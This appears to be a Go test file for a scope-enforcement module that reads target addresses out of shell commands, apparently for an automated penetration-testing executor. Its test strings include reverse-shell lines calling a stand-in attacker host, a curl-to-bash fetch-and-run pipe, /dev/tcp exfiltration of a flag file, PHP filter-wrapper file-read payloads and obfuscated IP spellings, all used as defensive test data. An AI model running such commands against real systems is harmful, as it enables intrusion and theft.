package scoperules

import (
	"encoding/json"
	"net"
	"strings"
	"testing"
)

// The object axis reads what a command actually touches. A variable spliced
// into a host, a range, a list file or a bare decimal is not a literal
// address, and a read verb's argument is text, not a target: each row is one
// acceptance line of the extraction fix, stated as the targets the fence
// names (or must not name).
func TestCommandTargetsReadsOnlyLiteralTargets(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"literal ipv4", `nmap -sV 10.0.0.5`, []string{"10.0.0.5"}},
		{"bare decimal is an address", `nmap -sV 167772165`, []string{"10.0.0.5"}},
		{"bare decimal below 2^24 is a count", `dd if=/dev/zero of=x bs=16777215 count=10`, nil},
		{"a size above 2^24 spelled as a whole word is read as an address (accepted residual)", `curl -s --max-filesize 167772165 http://203.0.113.5/`, []string{"10.0.0.5", "203.0.113.5"}},
		{"variable in the host is invisible", `H=attacker; bash -i >& /dev/tcp/$H.example.com/4444 0>&1`, nil},
		{"braced variable in the host is invisible", `H=attacker; bash -i >& /dev/tcp/${H}.example.com/4444 0>&1`, nil},
		{"variable in a URL host is invisible", `curl http://$HOST.example.com/x`, nil},
		{"fragment does not replace the URL host", `curl 'http://192.168.1.1#@10.0.0.5/'`, []string{"192.168.1.1"}},
		{"userinfo still yields the host", `curl 'http://user:pass@10.0.0.5:8080/'`, []string{"10.0.0.5"}},
		{"range does not yield its first address", `nmap -sV 192.168.1.0-255`, nil},
		{"two-address range yields nothing", `nmap -sV 10.0.0.5-10.0.0.9`, nil},
		{"dotted wildcard yields nothing", `nmap -sV 192.168.1.*`, nil},
		{"cidr argument is still read", `nmap -sV 10.0.0.0/24`, []string{"10.0.0.0/24"}},
		{"sed expression is not a subnet", `sed 's/10.0.0.1/10.0.0.2/' config.yaml`, nil},
		{"read verb argument is not a target", `cat /etc/hosts | grep 192.168.1.1`, nil},
		{"grep pattern is not a target", `grep -r 10.0.0.5 /etc/nginx/`, nil},
		{"path piece is not a target", `sed -i 's#10.0.0.5/x#y#' notes.txt`, nil},
		{"version is not a target", `pip install opencv-python==4.10.0.84`, nil},
		{"dev tcp redirection is a target", `cat flag.txt > /dev/tcp/10.0.0.5/4444`, []string{"10.0.0.5"}},
		{"read verb with substitution still reaches the URL", `echo "$(curl -s http://10.0.0.5/)"`, []string{"10.0.0.5"}},
		{"address with port is a target", `curl 10.0.0.5:8080/x`, []string{"10.0.0.5"}},
		{"comma list is read in full", `nmap -sV 10.0.0.5,10.0.0.6`, []string{"10.0.0.5", "10.0.0.6"}},
		{"remote command keeps its host", `ssh root@10.0.0.5 'uptime'`, []string{"10.0.0.5"}},
		{"user host with a quoted remote read", `ssh root@10.0.0.5 "sed 's/10.0.0.1/x/' f"`, []string{"10.0.0.5"}},
		{"assignment before a read verb still masks", `X=1 grep 10.0.0.5 /etc/hosts`, nil},
		{"assigned address is still a target", `RHOST=10.0.0.5 python3 exp.py`, []string{"10.0.0.5"}},
		{"port range is not an address range", `nmap -sV -p 1-1000 10.0.128.5`, []string{"10.0.128.5"}},
	}
	for _, tc := range cases {
		got := CommandTargets(tc.cmd)
		if strings.Join(got, " ") != strings.Join(tc.want, " ") {
			t.Errorf("%s: %q\n got %q\nwant %q", tc.name, tc.cmd, got, tc.want)
		}
	}
}

// Indirect target forms set the opaque marker: the command still passes when
// no row hits (reading nothing is the designed outcome), and the verdict's
// reason says the object axis saw nothing. Literal targets stay quiet.
func TestJudgeCommandNamesInvisibleTargets(t *testing.T) {
	marker := "目标不可见"
	opaque := []string{
		`T=192.168.; nmap -sV ${T}1`,
		`nmap -sV 192.168.1.0-255`,
		`nmap -sV 192.168.1.*`,
		`nmap -iL hosts.txt`,
		`nmap --target-file=targets.txt`,
		`H=attacker; bash -i >& /dev/tcp/$H.example.com/4444 0>&1`,
		`curl -s http://203.0.113.1/x | base64 -d | bash`,
		`nmap -sV $TARGETS`,
		`T=10.0.0.5 nmap -sV $T`,
	}
	clear := []string{
		`nmap -sV 10.0.0.5`,
		`nmap -sV 10.0.0.0/24`,
		`echo $HOME`,
		`ls *.txt`,
		`ssh -i $HOME/.ssh/id_rsa root@10.0.0.5`,
		`curl https://pypi.org/simple/`,
		`echo aGVsbG8= | base64 -d > /tmp/payload.bin`,
		`cd $DIR && python3 exploit.py`,
		`sed -n '1,$p' file`,
		`mkdir -p $HOME/work`,
		`X=1 grep 10.0.0.5 /etc/hosts`,
	}
	var set Set
	if err := json.Unmarshal([]byte(`{"enabled":true,"default_action":"record","rules":[]}`), &set.Command); err != nil {
		t.Fatal(err)
	}
	if err := parseCommandSection(&set.Command); err != nil {
		t.Fatal(err)
	}
	for _, cmd := range opaque {
		verdict, judged := set.JudgeCommand(cmd)
		if !judged || verdict.Action != ActionRecord {
			t.Errorf("%q: verdict %v %v, want a passing record", cmd, verdict.Action, judged)
			continue
		}
		if !strings.Contains(verdict.Reason, marker) {
			t.Errorf("%q: reason %q lacks the invisible-target marker", cmd, verdict.Reason)
		}
	}
	for _, cmd := range clear {
		verdict, _ := set.JudgeCommand(cmd)
		if strings.Contains(verdict.Reason, marker) {
			t.Errorf("%q: reason %q names an invisible target, want none", cmd, verdict.Reason)
		}
	}
}

// An out-of-range literal target is still named as refused, and an invisible
// one is named as invisible: the two never substitute for each other.
func TestJudgeCommandSeparatesRefusedFromInvisible(t *testing.T) {
	var set Set
	if err := json.Unmarshal([]byte(`{"enabled":true,"default_action":"record","rules":[
		{"action":"record","target":"10.0.0.0/8","content":"*"}]}`), &set.Command); err != nil {
		t.Fatal(err)
	}
	if err := parseCommandSection(&set.Command); err != nil {
		t.Fatal(err)
	}
	verdict, _ := set.JudgeCommand(`nmap -sV 10.0.0.5 192.168.1.1 ${EXTRA}`)
	if !strings.Contains(verdict.Reason, "target=192.168.1.1") {
		t.Errorf("refused target not named: %q", verdict.Reason)
	}
	if strings.Contains(verdict.Reason, "target=10.0.0.5") {
		t.Errorf("in-range target named as refused: %q", verdict.Reason)
	}
	if !strings.Contains(verdict.Reason, "目标不可见") {
		t.Errorf("invisible target not named: %q", verdict.Reason)
	}
}

// A CIDR argument is admitted by the row that carries its whole range and by
// a wider one, never by a narrower one; the last address of the range is the
// prefix's own, so an argument equal to the row is not "out of range".
func TestJudgeCommandCIDRArgumentAgainstRows(t *testing.T) {
	var set Set
	if err := json.Unmarshal([]byte(`{"enabled":true,"default_action":"review","rules":[
		{"id":"lab","action":"record","target":"10.0.128.0/18","content":"*"}]}`), &set.Command); err != nil {
		t.Fatal(err)
	}
	if err := parseCommandSection(&set.Command); err != nil {
		t.Fatal(err)
	}
	admitted := []string{`nmap -sV -p- 10.0.128.0/18`, `nmap -sV 10.0.130.0/24`, `nmap -sV 10.0.130.4/32`}
	for _, cmd := range admitted {
		verdict, judged := set.JudgeCommand(cmd)
		if !judged || verdict.Action != ActionRecord || verdict.RuleID == "" {
			t.Errorf("%q: verdict %v rule %q, want admitted by a row | %s", cmd, verdict.Action, verdict.RuleID, verdict.Reason)
		}
	}
	refused := []string{`nmap -sV 10.0.0.0/17`, `nmap -sV 10.0.127.0/24`, `nmap -sV 192.168.0.0/16`}
	for _, cmd := range refused {
		verdict, _ := set.JudgeCommand(cmd)
		if verdict.Action != ActionReview || !strings.Contains(verdict.Reason, "范围外 target=") {
			t.Errorf("%q: verdict %v, want held with a refused target | %s", cmd, verdict.Action, verdict.Reason)
		}
	}
	if got := CommandTargets("curl -s -m 10 http://10.0.100.58; echo"); strings.Join(got, " ") != "10.0.100.58" {
		t.Errorf("URL followed by a semicolon: got %q, want [10.0.100.58]", got)
	}
}

// Dotted names that are not hosts: a Python attribute, a file name, a
// JSONPath field. Inside inline code only URL and address literals are read.
func TestCommandTargetsIgnoresNonHostDottedNames(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"python attribute access", `python3 -c "import json; print(json.load(open('raw/challenges.json')))" | head -c 100`, nil},
		{"python with a URL keeps the URL host", `python3 -c "import requests; print(requests.get('http://10.0.188.66/api/x').status_code)"`, []string{"10.0.188.66"}},
		{"python with an address keeps the address", `python3 -c "import socket; s=socket.socket(); s.connect(('10.0.188.65',23))"`, []string{"10.0.188.65"}},
		{"python with a subnet keeps the subnet", `python3 scan.py --range 10.0.128.0/18`, []string{"10.0.128.0/18"}},
		{"node inline code", `node -e "const fs=require('fs'); console.log(fs.readFileSync('/etc/hosts','utf8'))"`, nil},
		{"perl inline code", `perl -e 'print scalar localtime(), "\n"'`, nil},
		{"php inline code", `php -r 'var_dump(json_decode(file_get_contents("php://stdin")));'`, nil},
		{"file names are not hosts", `for p in admin.php login.php a05.jar; do echo $p; done`, nil},
		{"compiled output file", `gcc x.c -o up.out && ./up.out`, nil},
		{"jsonpath fields", `kubectl get pods -o jsonpath='{.items[0].spec.nodeName}'`, nil},
		{"script path and data file", `python3 parse.py raw/challenges.json`, nil},
		{"real domain still read", `curl https://pypi.org/simple/`, []string{"pypi.org"}},
		{"internal tld still read", `ssh user@portal.internal`, []string{"portal.internal"}},
		{"file-looking path on a host", `curl http://10.0.188.66/admin.php`, []string{"10.0.188.66"}},
		{"host-looking name with a file suffix on a scheme-less URL", `curl 10.0.188.66/login.php`, []string{"10.0.188.66"}},
	}
	for _, tc := range cases {
		got := CommandTargets(tc.cmd)
		if strings.Join(got, " ") != strings.Join(tc.want, " ") {
			t.Errorf("%s: %q\n got %q\nwant %q", tc.name, tc.cmd, got, tc.want)
		}
	}
}

// More program text that carries dotted names: PHP filter wrappers, a
// module passed to -m, a dotted package name, a here-document body and a
// URL with non-ASCII text glued to it. None names a host; the addresses
// inside them still do.
func TestCommandTargetsIgnoresProgramText(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"php filter wrapper in a parameter", `curl -s "http://10.0.188.65/index.php?file=php://filter/convert.base64-encode/resource=config.php"`, []string{"10.0.188.65"}},
		{"php filter wrapper on its own", `printf 'php://filter/convert.base64-encode/resource=index' > payloads.txt`, nil},
		{"php filter wrapper in a word list", `for x in "php://filter/convert.base64-encode/resource=index" "../about"; do curl -s "http://10.0.188.65/?x=$x" -o raw/out.html; done`, []string{"10.0.188.65"}},
		{"python module", `python3 -m json.tool raw/challenges.json`, nil},
		{"python dotted module", `python3 -m http.server 8000`, nil},
		{"dotted package name", `pip install zope.interface ruamel.yaml`, nil},
		{"here-document body", "python3 - <<'PY'\nimport json\nprint(json.load(open('raw/challenges.json')))\nPY", nil},
		{"here-document with an address keeps it", "cat > exp.py <<'EOF'\nimport requests\nr = requests.get('http://10.0.188.66/api/x')\nprint(r.status_code)\nEOF\npython3 exp.py", []string{"10.0.188.66"}},
		{"url with non-ascii text glued to it", `printf '%s' "http://10.0.188.66）已开但未响应" > notes.md`, nil},
		{"address followed by non-ascii text", `nmap -sV 10.0.188.66）`, []string{"10.0.188.66"}},
		{"a real dotted host is still read", `curl https://files.pythonhosted.org/x.whl`, []string{"files.pythonhosted.org"}},
	}
	for _, tc := range cases {
		got := CommandTargets(tc.cmd)
		if strings.Join(got, " ") != strings.Join(tc.want, " ") {
			t.Errorf("%s: %q\n got %q\nwant %q", tc.name, tc.cmd, got, tc.want)
		}
	}
}

// A dotted name in a file's position is a file: a path piece, the receiving
// end of a redirection or an output option, the argument of a command that
// only handles files. Hosts in host positions are still read.
func TestCommandTargetsIgnoresFilePositions(t *testing.T) {
	notHosts := []string{
		"cat >> .zrcin/facts.jsonl <<'EOF'\n{\"kind\":\"loot\",\"note\":\"a.b\"}\nEOF",
		"mkfifo in.fifo; cat raw/relay.pl > in.fifo 2> relay.err",
		"python3 sh.py -put raw/relay.pl /tmp",
		"cp exploit.py /tmp && chmod +x /tmp/exploit.py && python3 /tmp/exploit.py data.jsonl",
		"touch notes.log; tee -a notes.log",
		"tar czf case.tgz raw/; unzip -o case.zip -d raw/",
		"sha256sum payload.bin > sums.txt; md5sum sums.txt",
		"for f in *.jsonl; do cat \"$f\"; done",
		"objdump -d a05.jar; readelf -h elf.bin",
	}
	for _, cmd := range notHosts {
		if got := CommandTargets(cmd); len(got) != 0 {
			t.Errorf("%q: got %q, want no target", cmd, got)
		}
	}
	hosts := []struct {
		cmd  string
		want []string
	}{
		{"curl https://pypi.org/simple/", []string{"pypi.org"}},
		{"git clone https://github.com/org/repo.git", []string{"github.com"}},
		{"ssh user@portal.internal", []string{"portal.internal"}},
		{"nc -zv portal.internal 443", []string{"portal.internal"}},
		{"ping -c1 db.corp", []string{"db.corp"}},
		{"nmap -sV box.lan", []string{"box.lan"}},
		{"dig +short example.com", []string{"example.com"}},
		{"wget http://10.0.188.66/big.zip", []string{"10.0.188.66"}},
		{"curl -s -o up.out http://10.0.188.66/", []string{"10.0.188.66"}},
		{"ssh root@10.0.188.66 'cat /flag.txt' > flag.out", []string{"10.0.188.66"}},
	}
	for _, c := range hosts {
		if got := CommandTargets(c.cmd); strings.Join(got, " ") != strings.Join(c.want, " ") {
			t.Errorf("host %q: got %q, want %q", c.cmd, got, c.want)
		}
	}
}

// A hex or octal constant in program text is not an address. Only the full
// 32-bit hex spelling tools actually use for an address is normalized;
// shellcode and byte literals (0xff, 0xa5, 0377) stay what they are.
func TestCommandTargetsIgnoresShortHexConstants(t *testing.T) {
	code := `python3 - <<'PY'
payload = b"\x90" + bytes([0xff, 0xa5, 0x4130]) + (0377).to_bytes(1, "big")
print(0x1348, 0x7f)
PY`
	if got := CommandTargets(code); len(got) != 0 {
		t.Errorf("hex constants: got %q, want no target", got)
	}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"curl http://0x0a000105/", []string{"10.0.1.5"}},
		{"curl http://167772165/x", []string{"10.0.0.5"}},
		{"nc 0x0a006301 80", []string{"10.0.99.1"}},
		{"python3 solve.py 0xffffffff 0xdeadbeef", nil},
		{"./exp 0xffffffff; echo 0xdeadbeef", nil},
		{"curl http://0xa9fe0501/", []string{"169.254.5.1"}},
		{"curl http://0x0a.0.99.1/", []string{"10.0.99.1"}},
		{"nmap -sV 010.000.000.001", []string{"8.0.0.1"}},
		{"nmap -sV 167772165", []string{"10.0.0.5"}},
	} {
		if got := CommandTargets(c.cmd); strings.Join(got, " ") != strings.Join(c.want, " ") {
			t.Errorf("%s: got %q, want %q", c.cmd, got, c.want)
		}
	}
}

// The node's own interface addresses are never out of range: an executor
// that binds a listener on the node and has the target call back to it
// names the node, not a foreign target. Loopback is already exempt.
func TestCommandTargetsIgnoresOwnAddresses(t *testing.T) {
	var own []string
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		t.Skipf("no interface addresses: %v", err)
	}
	for _, a := range addrs {
		if ipnet, ok := a.(*net.IPNet); ok && ipnet.IP.To4() != nil {
			own = append(own, ipnet.IP.String())
		}
	}
	if len(own) == 0 {
		t.Skip("no IPv4 interface address on this machine")
	}
	for _, ip := range own {
		cmd := "python3 -m http.server 18099 --bind " + ip + " & curl -s http://" + ip + ":18099/CBTEST"
		if got := CommandTargets(cmd); len(got) != 0 {
			t.Errorf("%s is this node's own address: got %q, want no target", ip, got)
		}
	}
	if got := CommandTargets("curl -s http://10.0.188.66:18099/CBTEST"); strings.Join(got, " ") != "10.0.188.66" {
		t.Errorf("a foreign address: got %q, want [10.0.188.66]", got)
	}
}

// A dotted name followed by an equals sign is the name of a form field or
// a parameter, not a host — including inside a fuzzing word list where a
// percent-encoded prefix leaves a bare label in front of the dot.
func TestCommandTargetsIgnoresFormNames(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"form field with a dotted name", `curl -s -m 8 --data-urlencode 'php_code.execute=$_==[]' http://10.0.188.64/control.php`, []string{"10.0.188.64"}},
		{"fuzzing word list of parameter spellings", `C="curl -s"; for body in 'php_code.execute%00=1' 'php_code.exec%75te=1' 'php_code.execute==1' 'php_code%20.execute=1' 'php_code%5fcode.execute=1'; do $C -s --data-binary "$body" http://10.0.188.64/control.php; done`, []string{"10.0.188.64"}},
		{"query parameter with a dotted name", `curl -s 'http://10.0.188.64/x?a.b.c=1'`, []string{"10.0.188.64"}},
		{"a host is still read", `curl -s https://pypi.org/simple/`, []string{"pypi.org"}},
	}
	for _, tc := range cases {
		if got := CommandTargets(tc.cmd); strings.Join(got, " ") != strings.Join(tc.want, " ") {
			t.Errorf("%s: %q\n got %q\nwant %q", tc.name, tc.cmd, got, tc.want)
		}
	}
}
